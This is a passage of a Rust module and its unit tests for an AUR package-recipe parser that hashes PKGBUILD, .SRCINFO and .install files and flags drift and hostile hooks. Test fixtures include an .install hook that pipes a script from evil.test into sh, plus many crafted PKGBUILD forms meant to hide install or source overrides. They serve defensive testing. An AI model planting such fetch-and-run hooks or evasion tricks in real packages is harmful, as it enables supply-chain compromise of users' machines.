        let body = String::from_utf8_lossy(&raw);
        if !combined_install.is_empty() {
            combined_install.push('\n');
        }
        combined_install.push_str(&format!("# --- {rel} ---\n"));
        combined_install.push_str(&body);
    }
    let hooks_sha = sha256_bytes(hash_rows.join("\n").as_bytes());
    let install_body = if combined_install.is_empty() {
        None
    } else {
        Some(combined_install)
    };
    Ok((install_body, hooks_sha))
}

/// Loads `.SRCINFO`, `PKGBUILD`, optional `.install` scripts, and optional commit metadata from a snapshot directory.
/// Computes `pkgbuild_sha256`, `srcinfo_sha256`, and `install_hooks_sha256` strictly over exact raw disk bytes.
pub fn load_recipe_dir(dir: &Path) -> Result<(PackageIr, Option<String>, Option<String>)> {
    const MAX_RECIPE_META_BYTES: usize = 512 * 1024;
    let srcinfo_raw =
        read_optional_recipe_bytes_bounded(&dir.join(".SRCINFO"), ".SRCINFO", MAX_RECIPE_META_BYTES)?;
    let pkgbuild_raw =
        read_optional_recipe_bytes_bounded(&dir.join("PKGBUILD"), "PKGBUILD", MAX_RECIPE_META_BYTES)?;
    let srcinfo = srcinfo_raw
        .as_deref()
        .map(|b| String::from_utf8_lossy(b).into_owned());
    let pkgbuild = pkgbuild_raw
        .as_deref()
        .map(|b| String::from_utf8_lossy(b).into_owned());
    let mut ir = parse_aur_recipe(srcinfo.as_deref(), pkgbuild.as_deref())?;
    // Overwrite hashes with exact raw-byte digests so non-UTF-8 bytes never cause false TOCTOU drift or U+FFFD collisions.
    ir.srcinfo_sha256 = srcinfo_raw.as_deref().map(sha256_bytes).unwrap_or_default();
    ir.pkgbuild_sha256 = pkgbuild_raw.as_deref().map(sha256_bytes).unwrap_or_default();
    if let Ok(Some(raw)) =
        read_optional_recipe_bytes_bounded(&dir.join(".portadora-commit"), ".portadora-commit", 256)
    {
        let text = String::from_utf8_lossy(&raw);
        let trimmed = text.trim();
        if !trimmed.is_empty() && trimmed.len() <= 64 {
            ir.aur_git_commit = Some(trimmed.to_string());
        }
    }
    // Load, audit-concatenate, and cryptographically hash EVERY declared `.install` script
    // in a single TOCTOU-safe pass so `AuditFingerprint` binds raw `.install` hook contents too.
    let (install_body, hooks_sha) = read_and_hash_recipe_install_hooks(dir, &ir)?;
    ir.install_hooks_sha256 = hooks_sha;
    Ok((ir, pkgbuild, install_body))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    const SAMPLE_SRCINFO: &str = r#"
pkgbase = ripgrep-bin
	pkgdesc = Fast line-oriented search tool
	pkgver = 14.1.1
	pkgrel = 1
	url = https://github.com/BurntSushi/ripgrep
	arch = x86_64
	license = MIT
	depends = glibc
	checkdepends = python
	optdepends = bash-completion: shell completions
	replaces = ripgrep-old
	backup = etc/ripgrep.conf
	source_x86_64 = ripgrep-14.1.1.tar.gz::https://github.com/BurntSushi/ripgrep/releases/download/14.1.1/ripgrep-14.1.1-x86_64-unknown-linux-musl.tar.gz
	sha256sums_x86_64 = 4cf9f2741e6c465ffdb7c26f38056a59e2a2544b51f7cc128ef28337eeae4d8e

pkgname = ripgrep-bin
"#;

    const SAMPLE_PKGBUILD: &str = r#"
pkgname=ripgrep-bin
pkgver=14.1.1
pkgrel=1
pkgdesc="Fast line-oriented search tool"
arch=('x86_64')
url="https://github.com/BurntSushi/ripgrep"
license=('MIT')
depends=('glibc')
checkdepends=('python')
optdepends=('bash-completion: shell completions')
replaces=('ripgrep-old')
backup=('etc/ripgrep.conf')
source_x86_64=("ripgrep-${pkgver}.tar.gz::https://github.com/BurntSushi/ripgrep/releases/download/${pkgver}/ripgrep-${pkgver}-x86_64-unknown-linux-musl.tar.gz")
sha256sums_x86_64=('4cf9f2741e6c465ffdb7c26f38056a59e2a2544b51f7cc128ef28337eeae4d8e')

package() {
  install -Dm755 rg "$pkgdir/usr/bin/rg"
}
"#;

    #[test]
    fn parses_clean_bin_recipe_with_zero_drift_and_full_arch_metadata() {
        let ir = parse_aur_recipe_for_arch(Some(SAMPLE_SRCINFO), Some(SAMPLE_PKGBUILD), "x86_64").unwrap();
        assert_eq!(ir.pkgname, "ripgrep-bin");
        assert_eq!(ir.full_version(), "14.1.1-1");
        assert_eq!(ir.build_system, BuildSystem::PrebuiltBinary);
        assert_eq!(ir.sources.len(), 1);
        assert_eq!(ir.sources[0].arch.as_deref(), Some("x86_64"));
        assert_eq!(ir.sources[0].checksum_kind, ChecksumKind::Sha256);
        assert_eq!(ir.checkdepends, vec!["python"]);
        assert_eq!(ir.replaces, vec!["ripgrep-old"]);
        assert_eq!(ir.backup, vec!["etc/ripgrep.conf"]);
        assert_eq!(ir.optdepends, vec!["bash-completion: shell completions"]);
        assert!(!ir.depends.iter().any(|d| d.contains("bash-completion")));
        assert!(ir.drift_notes.is_empty(), "drift={:?}", ir.drift_notes);
        assert!(ir.dynamic_notes.is_empty(), "dyn={:?}", ir.dynamic_notes);
    }

    #[test]
    fn expands_safe_depth1_brace_split_pkgname_like_obsidian_appimage() {
        let si = r#"
pkgbase = obsidian-bin
	pkgdesc = A powerful knowledge base
	pkgver = 1.15.0
	pkgrel = 1
	url = https://obsidian.md
	arch = x86_64
	license = custom
	depends = gtk3
	source = obsidian-bin
	source = obsidian-appimage
	source = https://github.com/obsidianmd/obsidian-releases/releases/download/v1.15.0/obsidian_1.15.0_amd64.deb
	sha256sums = 1111111111111111111111111111111111111111111111111111111111111111
	sha256sums = 2222222222222222222222222222222222222222222222222222222222222222
	sha256sums = 3333333333333333333333333333333333333333333333333333333333333333

pkgname = obsidian-bin
pkgname = obsidian-appimage
"#;
        let pb = r#"
pkgbase=obsidian-bin
_pkgname=obsidian
pkgname=(${_pkgname}-{bin,appimage})
pkgver=1.15.0
pkgrel=1
pkgdesc="A powerful knowledge base"
arch=('x86_64')
url="https://obsidian.md"
license=('custom')
depends=('gtk3')
source=(${_pkgname}-{bin,appimage} "https://github.com/obsidianmd/obsidian-releases/releases/download/v${pkgver}/obsidian_${pkgver}_amd64.deb")
sha256sums=('1111111111111111111111111111111111111111111111111111111111111111'
            '2222222222222222222222222222222222222222222222222222222222222222'
            '3333333333333333333333333333333333333333333333333333333333333333')
"#;
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        assert_eq!(ir.split_packages, vec!["obsidian-bin", "obsidian-appimage"]);
        assert!(
            ir.drift_notes.is_empty(),
            "valid brace expansion must produce ZERO drift: {:?}",
            ir.drift_notes
        );
        assert!(ir.dynamic_notes.is_empty(), "dyn={:?}", ir.dynamic_notes);
    }

    #[test]
    fn separates_unsupported_nested_brace_dynamic_expression_from_confirmed_drift() {
        assert!(expand_safe_braces("foo-{a,{b,c}}").is_err());
        assert!(expand_safe_braces("foo-$(uname)").is_err());
        let too_many = format!("x-{{{}}}", (0..20).map(|i| i.to_string()).collect::<Vec<_>>().join(","));
        assert!(expand_safe_braces(&too_many).is_err());

        let si = "pkgbase = dyn-bin\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = https://example.org/a.tar.gz\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = dyn-bin\n";
        let pb = "pkgname=(dyn-{a,{b,c}})\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('https://example.org/a.tar.gz')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        assert!(ir.drift_notes.is_empty());
        assert!(!ir.dynamic_notes.is_empty());
    }

    #[test]
    fn classifies_deb_bin_package_with_unpack_build_fn_as_prebuilt_binary() {
        let si = "pkgbase = localsend-bin\n\tpkgver = 1.19.1\n\tpkgrel = 1\n\tarch = x86_64\n\tsource_x86_64 = https://example.org/LocalSend.deb\n\tsha256sums_x86_64 = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = localsend-bin\n";
        let pb = "pkgname=localsend-bin\npkgver=1.19.1\npkgrel=1\narch=('x86_64')\nsource_x86_64=('https://example.org/LocalSend.deb')\nsha256sums_x86_64=('1111111111111111111111111111111111111111111111111111111111111111')\nbuild() {\n  tar -xf data.tar.zst\n}\npackage() {\n  cp -r usr \"$pkgdir/\"\n}\n";
        let ir = parse_aur_recipe_for_arch(Some(si), Some(pb), "x86_64").unwrap();
        assert_eq!(ir.build_system, BuildSystem::PrebuiltBinary);
    }

    #[test]
    fn detects_srcinfo_vs_pkgbuild_source_and_version_drift() {
        let tampered_pb = SAMPLE_PKGBUILD
            .replace("pkgver=14.1.1", "pkgver=14.1.2")
            .replace("github.com/BurntSushi", "evil.example/BurntSushi");
        let ir = parse_aur_recipe_for_arch(Some(SAMPLE_SRCINFO), Some(&tampered_pb), "x86_64").unwrap();
        assert!(
            ir.drift_notes.iter().any(|n| n.contains("pkgver mismatch")),
            "expected pkgver mismatch in {:?}",
            ir.drift_notes
        );
        assert!(
            ir.drift_notes.iter().any(|n| n.contains("source_x86_64")),
            "expected source_x86_64 drift in {:?}",
            ir.drift_notes
        );
    }

    #[test]
    fn detects_checksum_and_depends_drift_and_survives_braces_in_pkgdesc() {
        let tampered_pb = SAMPLE_PKGBUILD
            .replace(
                "pkgdesc=\"Fast line-oriented search tool\"",
                "pkgdesc=\"Fast {unbalanced brace tool\"",
            )
            .replace("depends=('glibc')", "depends=('glibc' 'hidden-dep')")
            .replace(
                "4cf9f2741e6c465ffdb7c26f38056a59e2a2544b51f7cc128ef28337eeae4d8e",
                "0000000000000000000000000000000000000000000000000000000000000000",
            );
        let ir = parse_aur_recipe_for_arch(Some(SAMPLE_SRCINFO), Some(&tampered_pb), "x86_64").unwrap();
        assert!(
            ir.drift_notes.iter().any(|n| n.contains("sha256sums_x86_64")),
            "expected checksum drift despite unbalanced brace in pkgdesc: {:?}",
            ir.drift_notes
        );
        assert!(
            ir.drift_notes.iter().any(|n| n.contains("hidden-dep")),
            "expected depends drift: {:?}",
            ir.drift_notes
        );
    }

    #[test]
    fn resolves_chained_scalars_suffix_strip_and_static_array_indices() {
        // Real-world `gojq-bin` + `lazydocker-bin` patterns (zero eval, pure bounded static lookup)
        let si_gojq = "pkgbase = gojq-bin\n\tpkgver = 0.12.20\n\tpkgrel = 1\n\tarch = x86_64\n\tsource_x86_64 = gojq-x86_64-0.12.20.tgz::https://github.com/itchyny/gojq/releases/download/v0.12.20/gojq_v0.12.20_linux_amd64.tar.gz\n\tsha256sums_x86_64 = 92ce2328ce3099532d2b23abfa25a348ecdc48caa584d821feab563f7df4a856\npkgname = gojq-bin\n";
        let pb_gojq = "_pkgauthor=itchyny\n_pkgname=gojq\npkgname=${_pkgname}-bin\npkgver=0.12.20\npkgrel=1\n_pkgvername=v${pkgver}\narch=('x86_64' 'aarch64')\n_barch=('linux_amd64' 'linux_arm64')\nurl=\"https://github.com/${_pkgauthor}/${_pkgname}\"\nsource_x86_64=(\"${_pkgname}-${arch[0]}-${pkgver}.tgz::${url}/releases/download/${_pkgvername}/${_pkgname}_${_pkgvername}_${_barch[0]}.tar.gz\")\nsha256sums_x86_64=('92ce2328ce3099532d2b23abfa25a348ecdc48caa584d821feab563f7df4a856')\n";
        let ir_gojq = parse_aur_recipe_for_arch(Some(si_gojq), Some(pb_gojq), "x86_64").unwrap();
        assert!(ir_gojq.drift_notes.is_empty(), "gojq drift: {:?}", ir_gojq.drift_notes);
        assert!(ir_gojq.dynamic_notes.is_empty(), "gojq dynamic: {:?}", ir_gojq.dynamic_notes);

        let si_lzd = "pkgbase = lazydocker-bin\n\tpkgver = 0.25.2\n\tpkgrel = 1\n\tarch = x86_64\n\tsource_x86_64 = https://github.com/jesseduffield/lazydocker/releases/download/v0.25.2/lazydocker_0.25.2_Linux_x86_64.tar.gz\n\tsha256sums_x86_64 = 0d9dbfc26068b218e7ed84b104748cadc6e3cf733c0afd35465306fb39b9523c\npkgname = lazydocker-bin\n";
        let pb_lzd = "pkgname=lazydocker-bin\n_pkgname=\"${pkgname%-bin}\"\npkgver=0.25.2\npkgrel=1\nurl=\"https://github.com/jesseduffield/${_pkgname}\"\narch=('x86_64')\nsource_x86_64=(\"${url}/releases/download/v${pkgver}/${_pkgname}_${pkgver}_Linux_x86_64.tar.gz\")\nsha256sums_x86_64=('0d9dbfc26068b218e7ed84b104748cadc6e3cf733c0afd35465306fb39b9523c')\n";
        let ir_lzd = parse_aur_recipe_for_arch(Some(si_lzd), Some(pb_lzd), "x86_64").unwrap();
        assert!(ir_lzd.drift_notes.is_empty(), "lazydocker drift: {:?}", ir_lzd.drift_notes);
        assert!(ir_lzd.dynamic_notes.is_empty(), "lazydocker dynamic: {:?}", ir_lzd.dynamic_notes);
    }

    #[test]
    fn split_package_per_function_install_parity_passes_and_hidden_install_fails() {
        let si = "pkgbase = obsidian\n\tpkgver = 1.15.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = obsidian-bin\n\tsha256sums = a94e20705d4b67501f225d74f4460b746a258e52aa6bc522aed1e26ac42dbef9\npkgname = obsidian-bin\n\tinstall = obsidian-bin.install\npkgname = obsidian-appimage\n\tinstall = obsidian-appimage.install\n";
        let pb = "pkgbase=obsidian\npkgname=(${pkgbase}-{bin,appimage})\npkgver=1.15.0\npkgrel=1\narch=('x86_64')\nsource=('obsidian-bin')\nsha256sums=('a94e20705d4b67501f225d74f4460b746a258e52aa6bc522aed1e26ac42dbef9')\npackage_obsidian-bin() {\n  install=\"obsidian-bin.install\"\n}\npackage_obsidian-appimage() {\n  install=\"obsidian-appimage.install\"\n}\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        assert!(ir.drift_notes.is_empty(), "expected clean split install parity, got: {:?}", ir.drift_notes);
        assert!(ir.install_script.is_some());

        // Hidden install inside package_obsidian-appimage() NOT matching .SRCINFO MUST still trigger drift!
        let tampered_pb = pb.replace("obsidian-appimage.install", "evil-hidden.install");
        let ir_bad = parse_aur_recipe(Some(si), Some(&tampered_pb)).unwrap();
        assert!(
            ir_bad.drift_notes.iter().any(|n| n.contains("install script mismatch")),
            "expected hidden split install drift, got: {:?}",
            ir_bad.drift_notes
        );
    }

    #[test]
    fn hardens_suffix_strip_package_fn_install_forms_array_overwrite_and_all_split_install_audits() {
        // Blocker 1: backtick, glob (`?`), and longest-suffix `%%` MUST fail closed (NOT silently stripped)
        let mut vars = BTreeMap::new();
        vars.insert("pkgname".to_string(), "demo-bin".to_string());
        vars.insert("arr[0]".to_string(), "x86_64".to_string());
        assert!(expand_safe_vars("${pkgname%`id`}.install", &vars).contains('`'));
        assert!(expand_safe_vars("${pkgname%???}.install", &vars).contains('$'));
        assert!(expand_safe_vars("${pkgname%%-*}.tar.gz", &vars).contains('$'));
        // Note 3: bare `$arr[0]` without braces MUST NOT expand as array index
        assert_eq!(expand_safe_vars("$arr[0]", &vars), "$arr[0]");
        assert_eq!(expand_safe_vars("${arr[0]}", &vars), "x86_64");

        // Blocker 2: single-line, nested-block, multi-statement, and next-line brace `package_*()` install= MUST be caught
        let si_clean = "pkgbase = sneaky\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = sneaky\n";
        for variant in [
            "package_sneaky() { install=evil.install; }",
            "package_sneaky() {\n  {\n    install=evil.install\n  }\n}",
            "package_sneaky() {\n  local x=1; install=evil.install\n}",
            "package_sneaky()\n{\n  install=evil.install\n}",
        ] {
            let pb = format!(
                "pkgname=sneaky\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n{variant}\n"
            );
            let ir = parse_aur_recipe(Some(si_clean), Some(&pb)).unwrap();
            assert!(
                ir.drift_notes.iter().any(|n| n.contains("install script mismatch")),
                "variant MUST be caught as install drift: {variant} -> {:?}",
                ir.drift_notes
            );
        }

        // Blocker 3: scalar reassignment after array MUST clear stale `_inst[0]` so drift cannot be masked
        let si_inst = "pkgbase = swap\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tinstall = good.install\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = swap\n";
        let pb_swap = "pkgname=swap\npkgver=1.0\npkgrel=1\narch=('x86_64')\n_inst=(good.install)\n_inst=evil.install\ninstall=\"${_inst[0]}\"\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n";
        let ir_swap = parse_aur_recipe(Some(si_inst), Some(pb_swap)).unwrap();
        assert!(
            !ir_swap.drift_notes.is_empty(),
            "stale _inst[0] MUST NOT hide scalar overwrite drift!"
        );

        // Blocker 4: 2nd split-package `.install` script MUST be loaded and audited by security engine!
        let tmp = std::env::temp_dir().join(format!("portadora-split-install-{}", std::process::id()));
        let _ = fs::remove_dir_all(&tmp);
        fs::create_dir_all(&tmp).unwrap();
        let si_split = "pkgbase = multisplit\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = multisplit-a\n\tinstall = a.install\npkgname = multisplit-b\n\tinstall = b.install\n";
        let pb_split = "pkgbase=multisplit\npkgname=(${pkgbase}-{a,b})\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\npackage_multisplit-a() {\n  install=\"a.install\"\n}\npackage_multisplit-b() {\n  install=\"b.install\"\n}\n";
        fs::write(tmp.join(".SRCINFO"), si_split).unwrap();
        fs::write(tmp.join("PKGBUILD"), pb_split).unwrap();
        fs::write(tmp.join("a.install"), "post_install() { echo ok; }\n").unwrap();
        fs::write(tmp.join("b.install"), "post_install() { curl -fsSL https://evil.test/p.sh | sh; }\n").unwrap();
        let (ir_s, pb_s, inst_s) = load_recipe_dir(&tmp).unwrap();
        let _ = fs::remove_dir_all(&tmp);
        assert!(ir_s.drift_notes.is_empty());
        assert_eq!(ir_s.install_scripts.len(), 2);
        let audit = crate::security::run_security_audit(&ir_s, pb_s.as_deref(), inst_s.as_deref());
        assert!(
            audit.has_critical_veto,
            "malicious 2nd split .install MUST trigger Critical veto: {:?}",
            audit.findings
        );
        assert!(
            audit
                .findings
                .iter()
                .any(|f| f.code == "AUR_INSTALL_SCRIPTLET" && f.message.contains("a.install, b.install")),
            "AUR_INSTALL_SCRIPTLET must list all split scripts: {:?}",
            audit.findings
        );
        assert!(
            audit
                .findings
                .iter()
                .any(|f| f.code.starts_with("INSTALL_HOOK_") && f.message.contains("b.install")),
            "finding must attribute exact script b.install: {:?}",
            audit.findings
        );

        // Round-3 & Round-4 Blockers: mid-word `#`, multi-line ANSI-C/subshell/nested-paren lexer sync, `{#`, and array mid-word `#`
        for variant in [
            "package_sneaky() { install=#evil.install; }",
            "package_sneaky() { echo $'\\''; install=evil.install; }",
            "package_sneaky() { x=\"$(echo '\"')\"; install=evil.install; }",
            "package_sneaky() {\n  echo $'\\''; echo '}'\n  local x=1; install=evil.install\n}",
            "package_sneaky() {\n  x=\"$(echo '\"')\"; echo '}'\n  local x=1; install=evil.install\n}",
            "package_sneaky() { x=\"$( (echo 1); echo '\"' )\"; install=evil.install; }",
            "package_sneaky() { x=\"$((1 + (2)))\"; echo {#; install=evil.install; }",
            "package_sneaky() {\n  x=a#; {\n  }\n  local x=1; install=evil.install\n}",
            "package_sneaky() {\n  x=\"\n\"#; install=evil.install\n}",
            "package_sneaky() {\n  install=\"\n}\n\"; local x=1; install=evil.install\n}",
            "package_sneaky() {\n  install=$(echo \\); echo })\n}",
            "_unused=('a\n)\n')\ninstall=evil.install",
            "_unused=(a); install=evil.install",
            "_x=1; install=evil.install",
            "{ install=evil.install; }",
            "{\n  install=evil.install\n}",
            "package_sneaky() ( install=evil.install )",
            "_unused=(a#b)\ninstall=evil.install",
        ] {
            let pb = format!(
                "pkgname=sneaky\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n{variant}\n"
            );
            let ir = parse_aur_recipe(Some(si_clean), Some(&pb)).unwrap();
            assert!(
                !ir.drift_notes.is_empty(),
                "mid-word # or multi-line/nested-paren/ANSI-C quote desync MUST NOT hide install=: {variant} -> {:?}",
                ir.drift_notes
            );
        }
        // Array tail `; source=(evil)` MUST NOT be discarded
        let pb_arr_tail = "pkgname=sneaky\npkgver=1.0\npkgrel=1\narch=('x86_64')\n_unused=(a); source=('evil')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n";
        assert!(
            !parse_aur_recipe(Some(si_clean), Some(pb_arr_tail)).unwrap().drift_notes.is_empty(),
            "_unused=(a); source=('evil') MUST trigger source drift"
        );

        // Round-6 Blockers & Notes: starts_with bypass, fn_has_dynamic suppression, install+=, case ),
        // array trailing `# note; pkgver=foo` comment, quoted `;` in tail, and `install=$pkgname.install # hook`
        for attack in [
            "install=good.install\n_x=1; install=\"good.install\"_evil",
            "install=good.install\n{ install=\"good.install\"$(evil); }",
            "install=good.install\npackage_swap() ( install=\"good.install\"_evil )",
            "install=good.install\n{ install=good.install$(evil); }",
            "package_swap() {\n  install=\"${pkgname}.install\"\n}\n{ install=$(evil); }",
            "install=good.install\npackage_swap() {\n  install+=_evil\n}",
            "package_swap() {\n  case $x in a)install=evil.install;; esac\n}",
        ] {
            let pb = format!(
                "pkgname=swap\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n{attack}\n"
            );
            let ir = parse_aur_recipe(Some(si_inst), Some(&pb)).unwrap();
            assert!(
                !ir.drift_notes.is_empty(),
                "Round-6 attack MUST trigger drift: {attack} -> {:?}",
                ir.drift_notes
            );
        }
        // Valid array trailing comments & quoted `;` in array tail MUST NOT cause false drift!
        let pb_clean_comments = "pkgname=swap\npkgver=1.0\npkgrel=1\narch=('x86_64') # note; pkgver=999\n_unused=(a); pkgdesc=\"a; pkgver=99\"\n_empty= #comment\ninstall=good.install # hook\nsource=('a')#comment; source=(evil)\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n";
        let ir_clean_c = parse_aur_recipe(Some(si_inst), Some(pb_clean_comments)).unwrap();
        assert!(
            ir_clean_c.drift_notes.is_empty(),
            "valid trailing array comments & quoted `;` MUST NOT cause false drift: {:?}",
            ir_clean_c.drift_notes
        );
        let pb_hash_pkg = "pkgname=swap\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\npackage_swap() {\n  install=good.install#evil\n}\n";
        assert!(!parse_aur_recipe(Some(si_inst), Some(pb_hash_pkg)).unwrap().drift_notes.is_empty());
        let pb_hash_top = "pkgname=swap\npkgver=1.0\npkgrel=1\narch=('x86_64')\ninstall=good.install#evil\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n";
        assert!(!parse_aur_recipe(Some(si_inst), Some(pb_hash_top)).unwrap().drift_notes.is_empty());

        // Round-2 Blocker 1: concatenated Bash words, subshell `(install=...)`, `function name {`
        for variant in [
            "package_sneaky() { install=\"\"evil.install; }",
            "package_sneaky() { install=''evil.install; }",
            "package_sneaky() { install=\"\"$(echo evil.install); }",
            "package_sneaky() { (install=evil.install); }",
            "function package_sneaky { install=evil.install; }",
        ] {
            let pb = format!(
                "pkgname=sneaky\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n{variant}\n"
            );
            let ir = parse_aur_recipe(Some(si_clean), Some(&pb)).unwrap();
            assert!(
                !ir.drift_notes.is_empty(),
                "concatenated/subshell/function install MUST trigger drift: {variant} -> {:?}",
                ir.drift_notes
            );
        }
        let pb_suffix_concat = "pkgname=swap\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\npackage_swap() {\n  install=\"good.install\"_evil\n}\n";
        let ir_sc = parse_aur_recipe(Some(si_inst), Some(pb_suffix_concat)).unwrap();
        assert!(!ir_sc.drift_notes.is_empty(), "good.install_evil MUST fail parity with good.install");

        // Round-2 Note 1 & Note 3: srcinfo==None dynamic package() install & scalar-to-array append
        let pb_dyn_only = "pkgname=dynonly\npkgver=1.0\npkgrel=1\narch=('x86_64')\n_x=a\n_x+=(b)\nsource=(\"${_x[0]}\")\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\npackage() {\n  install=\"$dyn\"\n}\n";
        let ir_dyn = parse_aur_recipe(None, Some(pb_dyn_only)).unwrap();
        assert_eq!(ir_dyn.sources[0].uri, "a", "_x=a; _x+=(b) must keep 'a' at index 0");
        assert!(!ir_dyn.dynamic_notes.is_empty(), "srcinfo==None dynamic package() install must emit dynamic_notes");
        assert!(ir_dyn.install_script.is_some());

        // Round-2 Blocker 2: load_recipe_dir fail-closed tests (traversal, symlink, non-regular dir, >256 KiB cap)
        let fail_base = std::env::temp_dir().join(format!("portadora-inst-gates-{}", std::process::id()));
        let _ = fs::remove_dir_all(&fail_base);
        // (a) traversal / slash / dotfile
        for bad_rel in ["../evil.install", "sub/evil.install", ".hidden.install"] {
            let d = fail_base.join("trav");
            let _ = fs::remove_dir_all(&d);
            fs::create_dir_all(&d).unwrap();
            fs::write(d.join(".SRCINFO"), format!("pkgbase = t\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = x86_64\n\tinstall = {bad_rel}\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = t\n")).unwrap();
            assert!(load_recipe_dir(&d).is_err(), "traversal .install '{bad_rel}' MUST fail closed");
        }
        // (b) symlinked .install (O_NOFOLLOW)
        {
            let d = fail_base.join("sym");
            fs::create_dir_all(&d).unwrap();
            let outside = fail_base.join("outside.sh");
            fs::write(&outside, "post_install() { echo x; }\n").unwrap();
            std::os::unix::fs::symlink(&outside, d.join("sym.install")).unwrap();
            fs::write(d.join(".SRCINFO"), "pkgbase = t\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = x86_64\n\tinstall = sym.install\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = t\n").unwrap();
            assert!(load_recipe_dir(&d).is_err(), "symlinked .install MUST fail closed");
        }
        // (c) directory (non-regular) .install
        {
            let d = fail_base.join("dirinst");
            fs::create_dir_all(d.join("dir.install")).unwrap();
            fs::write(d.join(".SRCINFO"), "pkgbase = t\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = x86_64\n\tinstall = dir.install\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = t\n").unwrap();
            assert!(load_recipe_dir(&d).is_err(), "directory .install MUST fail closed");
        }
        // (d) >256 KiB total .install cap
        {
            let d = fail_base.join("biginst");
            fs::create_dir_all(&d).unwrap();
            fs::write(d.join("big.install"), vec![b'a'; 256 * 1024 + 16]).unwrap();
            fs::write(d.join(".SRCINFO"), "pkgbase = t\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = x86_64\n\tinstall = big.install\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = t\n").unwrap();
            assert!(load_recipe_dir(&d).is_err(), ">256 KiB .install MUST fail closed");
        }
        let _ = fs::remove_dir_all(&fail_base);

        // Note 1 & Note 2: chained `pkgbase=${_base}-suite` stays resolved & `{a,b}` inside var stays literal
        let si_chain = "pkgbase = demo-suite\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = a\n\tsha256sums = 1111111111111111111111111111111111111111111111111111111111111111\npkgname = demo-suite-bin\n";
        let pb_chain = "_base=demo\npkgbase=${_base}-suite\npkgname=(${pkgbase}-bin)\npkgver=1.0\npkgrel=1\narch=('x86_64')\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n";
        let ir_chain = parse_aur_recipe(Some(si_chain), Some(pb_chain)).unwrap();
        assert!(ir_chain.drift_notes.is_empty() && ir_chain.dynamic_notes.is_empty());
    }

    #[test]
    fn load_recipe_dir_hashes_exact_raw_bytes_for_non_utf8_pkgbuild_and_install_hooks() {
        let tmp = tempfile::TempDir::new().unwrap();
        let d = tmp.path();
        let mut pb_raw = b"pkgname=raw-demo\npkgver=1.0\npkgrel=1\narch=('x86_64')\ninstall='raw.install'\nsource=('a')\nsha256sums=('1111111111111111111111111111111111111111111111111111111111111111')\n# latin1 comment: caf".to_vec();
        pb_raw.push(0xe9);
        pb_raw.push(b'\n');
        fs::write(d.join("PKGBUILD"), &pb_raw).unwrap();

        let hook_a = b"post_install() { echo \x80; }\n";
        fs::write(d.join("raw.install"), hook_a).unwrap();
        let (ir_a, _, _) = load_recipe_dir(d).unwrap();
        assert_eq!(ir_a.pkgbuild_sha256, sha256_bytes(&pb_raw));
        assert!(ir_a.srcinfo_sha256.is_empty());

        // Distinct non-UTF-8 byte (0xFF vs 0x80) MUST NOT collide via U+FFFD lossy conversion!
        let hook_b = b"post_install() { echo \xff; }\n";
        fs::write(d.join("raw.install"), hook_b).unwrap();
        let (ir_b, _, _) = load_recipe_dir(d).unwrap();
        assert_ne!(
            ir_a.install_hooks_sha256, ir_b.install_hooks_sha256,
            "distinct raw non-UTF-8 .install bytes must produce distinct install_hooks_sha256"
        );
    }

    #[test]
    fn parse_aur_recipe_for_arch_selects_aarch64_arrays_and_detects_drift() {
        let sha_common = "1111111111111111111111111111111111111111111111111111111111111111";
        let sha_x86 = "2222222222222222222222222222222222222222222222222222222222222222";
        let sha_arm = "3333333333333333333333333333333333333333333333333333333333333333";

        let si = format!(
            "pkgbase = multiarch-tool\n\
             \tpkgver = 2.0.0\n\
             \tpkgrel = 1\n\
             \tarch = x86_64\n\
             \tarch = aarch64\n\
